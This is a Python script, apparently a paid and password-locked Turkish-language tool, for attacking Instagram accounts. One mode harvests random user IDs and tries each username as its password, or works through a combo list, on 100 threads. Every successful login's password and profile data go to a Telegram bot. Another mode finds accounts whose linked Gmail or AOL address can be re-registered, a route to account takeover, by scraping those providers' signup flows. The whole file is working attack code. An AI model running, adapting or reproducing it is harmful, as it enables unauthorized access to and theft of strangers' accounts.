import time
import sys
import os
import requests
import random
import string
from cfonts import render
from user_agent import generate_user_agent as ua

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

clear()

import time
import sys
import os
import requests
import random
import string
from cfonts import render
from user_agent import generate_user_agent as ua
from datetime import datetime

expiry_date = datetime(2026, 5, 20, 18, 0, 0)

if datetime.now() > expiry_date:
    print("❌ Time Limit Expired !! Program Finished 💗🫶🏻")
    exit()

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

clear()

AthexPy = render('Athex', colors=['white', 'red'], align='center')

print(f"\033[93m                    ✦ Aᴛʜᴇx Tʀᴀɪʟ Tᴏᴏʟ ✦ \033[0m")
print("—" * 60)
print(AthexPy)
print("—" * 60)
print(f"\033[91m   ✦ 𝐓ᴏᴏʟ 𝐁ʏ ➜ @PortalAthex ✦  \033[0m")
print("—" * 60)

print(f"\n\n\n\033[96m✦ 𝐄ɴᴛᴇʀ 𝐅ɪʟᴇ 𝐏ᴀss 𝐓ᴏ 𝐂ᴏɴᴛɪɴᴜᴇ 🔑\033[0m")
print("\n")

user_pass = input("\033[95m➤ \033[0m")

if user_pass != "@AᴛʜᴇxPʏ Tʀᴀɪʟ":
    print(f"\n\033[91m  INCORRECT PASS DETECTED BY @AthexPy  \033[0m")
    time.sleep(2)
    sys.exit()

print(f"\n\033[92m  CORRECT PASSWORD DETECTED BY @AthexPy ☑️  \033[0m")
time.sleep(2)

clear()

import requests
import random
import json, string
from threading import Thread
import os
from user_agent import generate_user_agent
from requests import post as pp
from user_agent import generate_user_agent as ggb
from random import choice as cc
from random import randrange as rr
import re
import hashlib
import uuid
from requests import get
import sys
import time
import gzip
import secrets
from urllib.parse import urlencode
from datetime import datetime

expiry_date = datetime(2026, 5, 20, 18, 0, 0)

if datetime.now() > expiry_date:
    print("❌ Time Limit Expired !! Program Finished 💗🫶🏻")
    exit()

try:
    import httpx
except ImportError:
    os.system('pip install httpx[http2]')
    import httpx

try:
    import brotli
except ImportError:
    os.system('pip install brotli')
    import brotli

try:
    from colorama import Fore, Style, init
except:
    os.system('pip install colorama')
    from colorama import Fore, Style, init

try:
    from cfonts import render, say
except:
    os.system('pip install python-cfonts')
    from cfonts import render, say

init(autoreset=True)

ATHEX_red = "\033[1m\033[31m"
SIKERGECRIM_green = "\033[1m\033[32m"
ATATURKSIKEN_yellow = "\033[1m\033[33m"
BOSALDIM_blue = "\033[1m\033[34m"
PURNA_SEKS_cyan = "\033[1m\033[36m"
ATHEX_white = "\033[1m\033[37m"
SIKERGECRIM_orange = "\033[1m\033[38;5;208m"
ATATURKSIKEN_reset = "\033[0m"

AthexPy = render('{ATHEX}', colors=['white', 'blue'], align='center')

def zarion_show_banner():
    os.system('cls' if os.name == 'nt' else 'clear')
    print('\033[1m\033[31m  THIS FILE EXPIRED ON MAY 20, 2026 | TIME 6.PM')
    print(f'''
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━   
              {AthexPy}
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━  
        DEV: @PortalAthex & DEV: @AthexPy
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━   
        ''')


BOT_TOKEN = ""
CHAT_ID = ""


try:
    HTTPX_IG_CLIENT = httpx.Client(http2=True, timeout=30, limits=httpx.Limits(max_connections=100))
except:
    HTTPX_IG_CLIENT = None

def ZARION_get_year(pk):
    try:
        pk = int(pk)
        if 1 < pk <= 1278889: return 2010
        elif 1279000 <= pk <= 17750000: return 2011
        elif 17750001 <= pk <= 279760000: return 2012
        elif 279760001 <= pk <= 900990000: return 2013
        elif 900990001 <= pk <= 1629010000: return 2014
        elif 1629010001 <= pk <= 2369359761: return 2015
        elif 2369359762 <= pk <= 4239516754: return 2016
        elif 4239516755 <= pk <= 6345108209: return 2017
        elif 6345108210 <= pk <= 10016232395: return 2018
        elif 10016232396 <= pk <= 27238602159: return 2019
        elif 27238602160 <= pk <= 43464475395: return 2020
        elif 43464475396 <= pk <= 50289297647: return 2021
        elif 50289297648 <= pk <= 57464707082: return 2022
        elif 57464707083 <= pk <= 63313426938: return 2023
        else: return "2024+"
    except: return "N/A"

def ZARION_get_reset_info(user):
    try:
        BASE_URL = "https://www.instagram.com"
        RESET_URL = "https://www.instagram.com/accounts/password/reset/"
        SEND_AJAX_URL = "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/"
        UA_WEB = ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36")
        UA_APP = ("Instagram 320.0.0.34.109 Android (33/13; 420dpi; 1080x2340; samsung; SM-A546B; a54x; exynos1380; tr_TR; 465123678)")
        
        session = requests.Session()
        try:
            session.get(BASE_URL, headers={"User-Agent": UA_WEB, "Accept": "text/html,application/xhtml+xml,*/*;q=0.9", "Accept-Language": "tr-TR,tr;q=0.9", "sec-fetch-dest": "document", "sec-fetch-mode": "navigate", "sec-fetch-site": "none"}, timeout=10)
            csrf = session.cookies.get_dict().get("csrftoken", "")
            if not csrf: return 'N/A'
                
            headers = {"User-Agent": UA_APP, "Accept": "*/*", "Accept-Language": "tr-TR,tr;q=0.9", "Accept-Encoding": "gzip, deflate, br", "Content-Type": "application/x-www-form-urlencoded", "Origin": BASE_URL, "Referer": RESET_URL, "X-CSRFToken": csrf, "X-IG-App-ID": "936619743392459", "X-Requested-With": "XMLHttpRequest", "X-Instagram-AJAX": "1", "X-ASBD-ID": "129477", "sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "same-origin"}
            data = urlencode({"email_or_username": user})
            r = session.post(SEND_AJAX_URL, data=data.encode(), headers=headers, timeout=10)
            result = r.json()
            if result.get("status") == "ok":
                return result.get("contact_point") or result.get("obfuscated_email") or result.get("masked_email") or "Gizli"
            return "N/A"
        finally:
            session.close()
    except: return "N/A"

def format_hit(data):
    lines = [
        "⋘─────━ 𝐀𝐓𝐇𝐄𝐗 𝐗 𝐏𝐘  ━─────⋙",
        
        f"🔥 Hits: {data.get('hits', '')}",
        f"👤 İsim: {data.get('isim', 'N/A')}",
        f"🏷️ Kullanıcı Adı: {data.get('kullanici_adi', 'N/A')}",
    ]
    if data.get('sifre'): lines.append(f"🔑 Şifre: {data.get('sifre')}")
    if data.get('email'): lines.append(f"📧 Email: {data.get('email')}")
    
    lines.extend([
        f"📈 Takipçi: {data.get('takipci', 0)}",
        f"👥 Takip: {data.get('takip', 0)}",
        f"📸 Post: {data.get('post', 0)}",
        f"📜 Bio: {data.get('bio', 'N/A')}",
        f"🔒 Gizli: {data.get('gizli', 'N/A')}",
        f"🆔 İd: {data.get('id', 'N/A')}",
        f"📅 Tarih: {data.get('tarih', 'N/A')}",
        f"🚀 Meta: {data.get('meta', 'N/A')}",
        f"🏢 Business: {data.get('business', 'N/A')}",
        f"✅ Doğrulanmış: {data.get('dogrulanmis', 'N/A')}",
        f"🔐 Reset: {data.get('reset', 'N/A')}",
        f"🔗 Link: {data.get('link', '')}",
        "⋅─────━⋘─────━ 𝐀𝐓𝐇𝐄𝐗 𝐗 𝐏𝐘  ━─────⋙─────⋙",
        "👤 Dev: @AthexPy | ATHEX",
        
    ])
    return "\n".join(lines)

zarion_show_banner()
BOT_TOKEN = input('🤖 Bot Token Girin: ').strip()
CHAT_ID = input('📢 Chat ID Girin: ').strip()

zarion_show_banner()
print(f"""
{PURNA_SEKS_cyan}┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
{PURNA_SEKS_cyan}┃ {BOSALDIM_blue}-> {AthexPy}ÇALIŞACAK TOOL'U SEÇ {BOSALDIM_blue}<- {PURNA_SEKS_cyan}               ┃
{PURNA_SEKS_cyan}┃━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┃
{PURNA_SEKS_cyan}┃ {SIKERGECRIM_orange}[1]{ATHEX_white} - META TOOL (Mail / Takipçi Filtreli)   {PURNA_SEKS_cyan}  ┃
{PURNA_SEKS_cyan}┃ {SIKERGECRIM_orange}[2]{ATHEX_white} - USER - PASS TOOL (Direkt Hızlı)      {PURNA_SEKS_cyan}  ┃
{PURNA_SEKS_cyan}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛
""")
TOOL_MODE = input(f"{SIKERGECRIM_green}-> {ATHEX_white}SEÇİMİNİZ (1/2): {ATATURKSIKEN_reset}")



if TOOL_MODE == '2':
    zarion_show_banner()
    print(f"""
[1] ➜ 2010 - 2013
[2] ➜ 2014 - 2016
[3] ➜ 2017 - 2020
[4] ➜ 2021 - 2024
[5] ➜ 2025 - 2026
[6] ➜ RANDOM YEAR
[7] ➜ EXIT (Dosyadan Oku)
""")
    zarion_ch = int(input('🔄 Seçiminiz: ').strip())
    zarion_show_banner()

    athex_hit = 0
    athex_bad = 0
    athex_rty = 0

    def zarion_disp(_u):
        os.system('cls' if os.name == 'nt' else 'clear')
        print(f"""
 ⠀⠀⠀⠀███ ]▄▄▄▄▄▄▄
▂▅████████▅▃▂   ☻
████████████] .  / ▌\╦─   
@@@@@@@@@@@@@@        /  \

━━━━━━━━━━ ATHEX X PAID
   USER-PASS ━━━━━━━━━━
• HIT : {athex_hit}
• BAD   : {athex_bad}
• GOOD   : {athex_rty}
• CHECK : {_u}
• DEV: @AthexPy | @PortalAthex
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
""")

    def zarion_send(_u, _p, _u_data):
        global _zarion_hit
        pk = _u_data.get('pk', 'N/A')
        
        hit_data = {
            'hits': _zarion_hit, 'isim': _u_data.get('full_name', 'N/A'), 'kullanici_adi': _u, 'sifre': _p,
            'takipci': _u_data.get('follower_count', 0), 'takip': _u_data.get('following_count', 0), 'post': _u_data.get('media_count', 0),
            'bio': _u_data.get('biography', 'N/A'), 'gizli': _u_data.get('is_private', False), 'id': pk,
            'tarih': ZARION_get_year(pk), 'meta': True if int(_u_data.get('follower_count', 0) or 0) >= 10 and int(_u_data.get('media_count', 0) or 0) >= 2 else False,
            'business': _u_data.get('is_business', False), 'dogrulanmis': _u_data.get('is_verified', False), 'reset': 'N/A',
            'link': f"https://www.instagram.com/{_u}"
        }
        
        _caption = format_hit(hit_data)
        try:
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", data={"chat_id": CHAT_ID, "text": _caption})
            with open("@VU_JX{US_PASSS}.txt", "a", encoding="utf-8") as _f: _f.write(_caption + '\n\n')
        except: pass

    def zarion_chklogin(_u, _p, _u_data):
        global _zarion_hit, _zarion_bad, _zarion_rty
        try:
            _pl = {"username": _u, "password": _p, "device_id": str(uuid.uuid4()), 'from_reg': 'false', '_csrftoken': 'missing', 'login_attempt_count': '0'}
            _hd = {'User-Agent': "Instagram 113.0.0.39.122 Android (30/11; 320dpi; 720x1339; realme; RMX3261; RMX3261; S19610AA1; en_CA)", 'Connection': "Keep-Alive", 'Accept-Encoding': "gzip", 'Cookie2': "$Version=1", 'Accept-Language': "en-CA, en-US", 'X-IG-Connection-Type': "WIFI", 'X-IG-Capabilities': "AQ==", 'Cookie': "mid=Z1X1aQABAAEAq4toJ71ehSMDn2Pq; csrftoken=soBcOp1Fev1JzR9iyqMZjlThIjdRZROn"}
            _rs = requests.post("https://i.instagram.com/api/v1/accounts/login/", data=_pl, headers=_hd).text
            if 'checkpoint_challenge_required' in _rs or 'logged_in_user' in _rs or 'logout' in _rs:
                _zarion_hit += 1; zarion_disp(_u); zarion_send(_u, _p, _u_data)
            elif 'years old' in _rs: _zarion_rty += 1; zarion_disp(_u)
            elif 'UserInvalidCredentials' in _rs or 'bad_password' in _rs: _zarion_bad += 1; zarion_disp(_u)
        except: pass

    zarion_yr_ranges = {1: (10000, 279760000), 2: (279760001, 2369359761), 3: (2369359762, 10016232395), 4: (10016232396, 63313426938), 5: (63313426939, 21254029834)}

    def zarion_fetch_logic(_mn, _mx):
        while True:
            try:
                _ls = ''.join(random.choice('eQ6xuzk5X8j6_fGvb0gJrc') for _ in range(16))
                _id = str(random.randrange(_mn, _mx))
                _hd = {'accept': '*', 'user-agent': 'Instagram 113.0.0.39.122 Android', 'x-fb-lsd': 'insta' + _ls}
                _dt = {'lsd': 'insta' + _ls, 'variables': '{"id":"' + _id + '","relay_header":false,"render_surface":"PROFILE"}', 'doc_id': '7397388303713986'}
                _res = requests.post('https://www.instagram.com/api/graphql', headers=_hd, data=_dt).json()
                _u_data = _res['data']['user']
                _u = _u_data.get('username')
                if '_' not in _u: zarion_chklogin(_u, _u, _u_data)
            except: time.sleep(0.5)

    def zarion_start():
        if zarion_ch == 7:
            _path = input('📁 Dosya Yolu Girin: ').strip()
            try:
                with open(_path, 'r', encoding='utf-8') as _f: lines = [l.strip() for l in _f if l.strip()]
                for line in lines:
                    if ':' in line: u, p = line.split(':', 1); Thread(target=zarion_chklogin, args=(u.strip(), p.strip(), {})).start()
                    else: Thread(target=zarion_chklogin, args=(line.strip(), line.strip(), {})).start()
            except: print("❌ Dosya Okunamadı!")
        elif zarion_ch == 6:
            for _ in range(100): _c = random.choice(list(zarion_yr_ranges.keys())); _mn, _mx = zarion_yr_ranges[_c]; Thread(target=zarion_fetch_logic, args=(_mn, _mx)).start()
        elif zarion_ch in zarion_yr_ranges: _mn, _mx = zarion_yr_ranges[zarion_ch]; [Thread(target=zarion_fetch_logic, args=(_mn, _mx)).start() for _ in range(100)]

    zarion_start()



elif TOOL_MODE == '1':
    SIKERGECRIM_bbk = 10000
    ATATURKSIKEN_id_range = 21254029834
    ZARION_MIN_FOLLOWERS = 0
    ZARION_MIN_POSTS = 0
    
    zarion_show_banner()
    print(f"""
{PURNA_SEKS_cyan}┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
{PURNA_SEKS_cyan}┃ {BOSALDIM_blue}-> {ATHEX_white}META MOD SEÇ {BOSALDIM_blue}<- {PURNA_SEKS_cyan}                          ┃
{PURNA_SEKS_cyan}┃━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┃
{PURNA_SEKS_cyan}┃ {SIKERGECRIM_orange}[1]{ATHEX_white} - 100+ TAKİPÇİ FİLTRESİ (Direkt Başlar)  {PURNA_SEKS_cyan}┃
{PURNA_SEKS_cyan}┃ {SIKERGECRIM_orange}[2]{ATHEX_white} - YIL SEÇİMİ + RANDOM HESAPLAR           {PURNA_SEKS_cyan}┃
{PURNA_SEKS_cyan}┃ {SIKERGECRIM_orange}[3]{ATHEX_white} - YIL + TAKİPÇİ + POST FİLTRESİ         {PURNA_SEKS_cyan}┃
{PURNA_SEKS_cyan}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛
""")
    ZARION_MODE = input(f"{SIKERGECRIM_green}-> {EUREX_white}MOD SEÇ (1/2/3): {ATATURKSIKEN_reset}")

    if ZARION_MODE == '1': 
        ZARION_MIN_FOLLOWERS = 100
        SIKERGECRIM_bbk = 4239516755
        ATATURKSIKEN_id_range = 10016232395
    elif ZARION_MODE in ('2', '3'):
        print(f"""
{SIKERGECRIM_orange}[1]{ATHEX_white}  ➜ 2011
{SIKERGECRIM_orange}[2]{ATHEX_white}  ➜ 2012
{SIKERGECRIM_orange}[3]{ATHEX_white}  ➜ 2013
{SIKERGECRIM_orange}[4]{ATHEX_white}  ➜ 2014
{SIKERGECRIM_orange}[5]{ATHEX_white}  ➜ 2015
{SIKERGECRIM_orange}[6]{ATHEX_white}  ➜ 2016
{SIKERGECRIM_orange}[7]{ATHEX_white}  ➜ 2017
{SIKERGECRIM_orange}[8]{ATHEX_white}  ➜ 2018
{SIKERGECRIM_orange}[9]{ATHEX_white}  ➜ 2019
{SIKERGECRIM_orange}[10]{ATHEX_white} ➜ 2020
{SIKERGECRIM_orange}[11]{ATHEX_white} ➜ 2021
{SIKERGECRIM_orange}[12]{ATHEX_white} ➜ 2022
{SIKERGECRIM_orange}[13]{ATHEX_white} ➜ 2023
{SIKERGECRIM_orange}[14]{ATHEX_white} ➜ 2024+
{SIKERGECRIM_orange}[0]{ATHEX_white}  ➜ TÜM YILLAR
""")
        yil_sec = input("Yıl Seç: ")
        META_YEARS = {
            '1': (1279000, 17750000), '2': (17750001, 279760000), '3': (279760001, 900990000), 
            '4': (900990001, 1629010000), '5': (1629010001, 2369359761), '6': (2369359762, 4239516754), 
            '7': (4239516755, 6345108209), '8': (6345108210, 10016232395), '9': (10016232396, 27238602159), 
            '10': (27238602160, 43464475395), '11': (43464475396, 50289297647), '12': (50289297648, 57464707082),
            '13': (57464707083, 63313426938), '14': (63313426939, 66000000000), '0': (10000, 66000000000)
        }
        if yil_sec in META_YEARS: SIKERGECRIM_bbk, ATATURKSIKEN_id_range = META_YEARS[yil_sec]
        else: exit()
        if ZARION_MODE == '3':
            try: ZARION_MIN_FOLLOWERS = int(input("Min Takipçi: ")); ZARION_MIN_POSTS = int(input("Min Post: "))
            except: pass
    else: exit()

    ATATURKSIKEN_hits = 0; BOSALDIM_badinsta = 0; PURNA_SEKS_bademail = 0; ATLASISISIKTIM_goodig = 0; SIKERGECRIM_total = 0
    ZARION_infoinsta = {}

    def ZARION_pppp():
        os.system('clear')
        sys.stdout.write(f" [True] : {ATATURKSIKEN_hits}\n [Gen] : {BOSALDIM_badinsta}\n [False] : {PURNA_SEKS_bademail}\n [Bad] : {ATLASISISIKTIM_goodig}\n")
        sys.stdout.flush()

    # DİKKAT: HTTPX_IG_CLIENT KULLANARAK TEK SOCKETTEN 80 THREAD GÖNDERİYOR (BAN YEMİYOR)
    def BOSALDIM_check_instagram_email(mail):
        try:
            if HTTPX_IG_CLIENT:
                response = HTTPX_IG_CLIENT.post(
                    "https://i.instagram.com/api/v1/users/check_email/", 
                    content=f"email={mail}".encode(),
                    headers={
                        'User-Agent': "Instagram 166.0.0.30.120 Android (30/11; 1440dpi; 2560x1440; samsung; SM-G973F; x86_64; tablet; en_US; kirin)",
                        'Content-Type': "application/x-www-form-urlencoded; charset=UTF-8"
                    }
                )
            else:
                response = requests.post("https://i.instagram.com/api/v1/users/check_email/", data=f"email={mail}", headers={'User-Agent': "Instagram 166.0.0.30.120 Android (30/11; 1440dpi; 2560x1440; samsung; SM-G973F; x86_64; tablet; en_US; kirin)", 'Content-Type': "application/x-www-form-urlencoded; charset=UTF-8"}, timeout=10)
            result = response.json()
            if result.get("available") == False or result.get("taken") == True:
                return True
            else:
                return False
        except: return False

    ATLASISISIKTIM_yy = 'azertyuiopmlkjhgfdsqwxcvbn'

    def ZARION_tll():
        while True:
            try:
                n1 = ''.join(cc(ATLASISISIKTIM_yy) for i in range(rr(6, 9))); n2 = ''.join(cc(ATLASISISIKTIM_yy) for i in range(rr(3, 9))); host = ''.join(cc(ATLASISISIKTIM_yy) for i in range(rr(15, 30)))
                he3 = {"accept": "*", "content-type": "application/x-www-form-urlencoded;charset=UTF-8", "google-accounts-xsrf": "1", 'user-agent': str(ggb())}
                res1 = requests.get('https://accounts.google.com/signin/v2/usernamerecovery?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB', headers=he3, timeout=10)
                tok = re.search(r'data-initial-setup-data=\"%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&', res1.text).group(2)
                cookies = {'__Host-GAPS': host}
                headers = {'authority': 'accounts.google.com', 'accept': '*', 'content-type': 'application/x-www-form-urlencoded;charset=UTF-8', 'google-accounts-xsrf': '1', 'origin': 'https://accounts.google.com', 'referer': 'https://accounts.google.com/signup/v2/createaccount?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&theme=mn', 'user-agent': ggb()}
                data = {'f.req': f'["{tok}","{n1}","{n2}","{n1}","{n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]', 'deviceinfo': '[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,null,0,1,"",null,null,2,2]'}
                response = requests.post('https://accounts.google.com/_/signup/validatepersonaldetails', cookies=cookies, headers=headers, data=data, timeout=10)
                parts = str(response.text).split('",null,"')
                if len(parts) >= 2 and parts[1].split('"')[0] and '__Host-GAPS' in response.cookies.get_dict():
                    with open('tl.txt', 'w') as f: f.write(f'{parts[1].split(chr(34))[0]}//{response.cookies.get_dict()["__Host-GAPS"]}\n')
                    break
            except: 
                time.sleep(1)

    def SIKERGECRIM_Getaol():
        while True:
            try:
                qq = requests.get('https://login.aol.com/account/create', headers={'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36', 'accept-language': 'en-US,en;q=0.9'}, timeout=10)
                cookies = qq.cookies.get_dict(); tm1 = str(time.time()).split('.')[0]
                cookies.update({'gpp': 'DBAA', 'gpp_sid': '-1', '__gads': f'ID=c0M0fd00676f0ea1:T={tm1}:RT={tm1}:S=ALNI_MaEGaVTSG6nQFkSJ-RnxSZrF5q5XA', '__gpi': f'UID=00000cf0e8904e94:T={tm1}:RT={tm1}:S=ALNI_MYCzPrYn9967HtpDSITUe5Z4ZwGOQ', 'cmp': f't={tm1}&j=0&u=1---'})
                txt = qq.text
                specData = txt.split('name="attrSetIndex">\n        <input type="hidden" value="')[1].split('" name="specData">')[0]
                specId = txt.split('name="browser-fp-data" id="browser-fp-data" value="" />\n        <input type="hidden" value="')[1].split('" name="specId">')[0]
                crumb = txt.split('name="cacheStored">\n        <input type="hidden" value="')[1].split('" name="crumb">')[0]
                sessionIndex = txt.split('"acrumb">\n        <input type="hidden" value="')[1].split('" name="sessionIndex">')[0]
                acrumb = txt.split('name="crumb">\n        <input type="hidden" value="')[1].split('" name="acrumb">')[0]
                try: os.remove('aol_req.txt'); os.remove('aol_cok.txt')
                except: pass
                with open('aol_req.txt', 'a') as t: t.write(f"{specData}Π{specId}Π{crumb}Π{sessionIndex}Π{acrumb}\n")
                with open('aol_cok.txt', 'a') as g: g.write(str(cookies) + '\n')
                break
            except: 
                time.sleep(2)

    print(f"\n{SIKERGECRIM_green}[!] Gmail ve AOL Tokenleri Hazırlanıyor...{ATATURKSIKEN_reset}")
    ZARION_tll(); SIKERGECRIM_Getaol()
    print(f"{SIKERGECRIM_green}[✓] Tokenler Hazır. Tarama Başlıyor...{ATATURKSIKEN_reset}")

    def ATATURKSIKEN_check_gmail(email):
        global PURNA_SEKS_bademail, ATATURKSIKEN_hits
        try:
            if '@' in email: email = str(email).split('@')[0]
            if not os.path.exists('tl.txt'): return
            lines = open('tl.txt', 'r').read().splitlines()
            if not lines or '//' not in lines[0]: return
            o = lines[0]; parts = o.split('//', 1)
            if len(parts) < 2: return
            tl, host = parts
            headers = {'authority': 'accounts.google.com', 'accept': '*', 'content-type': 'application/x-www-form-urlencoded;charset=UTF-8', 'google-accounts-xsrf': '1', 'origin': 'https://accounts.google.com', 'referer': f'https://accounts.google.com/signup/v2/createusername?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&TL={tl}', 'user-agent': ggb()}
            data = ('continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&ddm=0&flowEntry=SignUp&service=mail&theme=mn' f'&f.req=%5B%22TL%3A{tl}%22%2C%22{email}%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888&cookiesDisabled=false&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D&gmscoreversion=undefined&flowName=GlifWebSignIn&')
            response = pp('https://accounts.google.com/_/signup/usernameavailability', params={'TL': tl}, cookies={'__Host-GAPS': host}, headers=headers, data=data, timeout=10)
            if '"gf.uar",1' in str(response.text):
                ZARION_pppp(); ok = email + '@gmail.com' if '@' not in email else email; username, gg_dom = ok.split('@'); BOSALDIM_InfoAcc(username, gg_dom)
            else: PURNA_SEKS_bademail += 1; ZARION_pppp()
        except: pass

    def BOSALDIM_check_aol(email):
        global ATATURKSIKEN_hits, PURNA_SEKS_bademail
        try:
            name = email.split('@')[0] if '@' in email else email
            if not os.path.exists('aol_req.txt') or not os.path.exists('aol_cok.txt'): return
            with open("aol_req.txt", "r") as f:
                for line in f: specData, specId, crumb, sessionIndex, acrumb = line.strip().split('Π')
            with open("aol_cok.txt", "r") as f:
                for line in f: cookies = eval(line.strip())
            headers = {'authority': 'login.aol.com', 'accept': '*', 'content-type': 'application/x-www-form-urlencoded; charset=UTF-8', 'origin': 'https://login.aol.com', 'referer': f'https://login.aol.com/account/create?specId={specId}&done=https%3A%2F%2Fwww.aol.com', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36', 'x-requested-with': 'XMLHttpRequest'}
            data = f'browser-fp-data=%7B%22language%22%3A%22en-US%22%2C%22colorDepth%22%3A24%2C%22deviceMemory%22%3A8%2C%22pixelRatio%22%3A1%2C%22hardwareConcurrency%22%3A4%2C%22timezoneOffset%22%3A-60%2C%22timezone%22%3A%22Africa%2FCasablanca%22%2C%22sessionStorage%22%3A1%2C%22localStorage%22%3A1%2C%22indexedDb%22%3A1%2C%22cpuClass%22%3A%22unknown%22%2C%22platform%22%3A%22Win32%22%2C%22doNotTrack%22%3A%22unknown%22%2C%22plugins%22%3A%7B%22count%22%3A5%2C%22hash%22%3A%222c14024bf8584c3f7f63f24ea490e812%22%7D%2C%22canvas%22%3A%22canvas%20winding%3Ayes~canvas%22%2C%22webgl%22%3A1%2C%22webglVendorAndRenderer%22%3A%22Google%20Inc.%20(Intel)~ANGLE%20(Intel%2C%20Intel(R)%20HD%20Graphics%204000%20(0x00000166)%20Direct3D11%20vs_5_0%20ps_5_0%2C%20D3D11)%22%2C%22adBlock%22%3A0%2C%22hasLiedLanguages%22%3A0%2C%22hasLiedResolution%22%3A0%2C%22hasLiedOs%22%3A0%2C%22hasLiedBrowser%22%3A0%2C%22touchSupport%22%3A%7B%22points%22%3A0%2C%22event%22%3A0%2C%22start%22%3A0%7D%2C%22fonts%22%3A%7B%22count%22%3A33%2C%22hash%22%3A%22edeefd360161b4bf944ac045e41d0b21%22%7D%2C%22audio%22%3A%22124.04347527516074%22%2C%22resolution%22%3A%7B%22w%22%3A%221600%22%2C%22h%22%3A%22900%22%7D%2C%22availableResolution%22%3A%7B%22w%22%3A%22860%22%2C%22h%22%3A%221600%22%7D%2C%22ts%22%3A%7B%22serve%22%3A1704793094844%2C%22render%22%3A1704793096534%7D%7D&specId={specId}&cacheStored=&crumb={crumb}&acrumb={acrumb}&sessionIndex={sessionIndex}&done=https%3A%2F%2Fwww.aol.com&googleIdToken=&authCode=&attrSetIndex=0&specData={specData}&multiDomain=&tos0=oath_freereg%7Cus%7Cen-US&firstName=ahmed&lastName=Mahos&userid-domain=yahoo&userId={name}&password=Drahmed2006##$$&mm=10&dd=24&yyyy=2000&signup='
            res = requests.post('https://login.aol.com/account/module/create', params={'validateField': 'userId'}, headers=headers, data=data, cookies=cookies, timeout=10).text
            if '{"errors":[]}' in res:
                ZARION_pppp(); ok = email + '@aol.com' if '@' not in email else email; username, gg_dom = ok.split('@'); BOSALDIM_InfoAcc(username, gg_dom)
            else: PURNA_SEKS_bademail += 1; ZARION_pppp()
        except: pass

    def PURNA_SEKS_check(email):
        global ATLASISISIKTIM_goodig, BOSALDIM_badinsta
        try:
            exists = BOSALDIM_check_instagram_email(email)
            if exists:
                if '@gmail.com' in email: ATATURKSIKEN_check_gmail(email)
                elif '@aol.com' in email: BOSALDIM_check_aol(email)
                ATLASISISIKTIM_goodig += 1; ZARION_pppp()
            else: BOSALDIM_badinsta += 1; ZARION_pppp()
        except: BOSALDIM_badinsta += 1

    def BOSALDIM_InfoAcc(username, gg_dom):
        global SIKERGECRIM_total, ATATURKSIKEN_hits
        rr_data = ZARION_infoinsta.get(username, {})
        Id = rr_data.get('pk', None); full_name = rr_data.get('full_name', None); fows = rr_data.get('follower_count', None); fowg = rr_data.get('following_count', None); pp_count = rr_data.get('media_count', None); isPraise = rr_data.get('is_private', None); bio = rr_data.get('biography', None); is_verified = rr_data.get('is_verified', None); bizz = rr_data.get('is_business', None)
        try: followers_int = int(fows) if fows else 0
        except: followers_int = 0
        try: posts_int = int(pp_count) if pp_count else 0
        except: posts_int = 0
        if ZARION_MIN_FOLLOWERS > 0 and followers_int < ZARION_MIN_FOLLOWERS: return
        if ZARION_MIN_POSTS > 0 and posts_int < ZARION_MIN_POSTS: return
        ATATURKSIKEN_hits += 1; SIKERGECRIM_total += 1; ZARION_pppp()
        try: meta = True if int(fows) >= 10 and int(pp_count) >= 2 else False
        except: meta = False
        obfuscated_email = ZARION_get_reset_info(username)
        
        hit_data = {
            'hits': SIKERGECRIM_total, 'isim': full_name, 'kullanici_adi': username,
            'email': f"{username}@{gg_dom}", 'takipci': fows, 'takip': fowg, 'post': pp_count,
            'bio': bio, 'gizli': isPraise, 'id': Id, 'tarih': ZARION_get_year(Id),
            'meta': meta, 'business': bizz, 'dogrulanmis': is_verified,
            'reset': obfuscated_email, 'link': f"https://www.instagram.com/{username}"
        }
        
        _caption = format_hit(hit_data)
        with open('@VU_JX{META_HITS}.txt', 'a') as ff: ff.write(f'{_caption}\n\n')
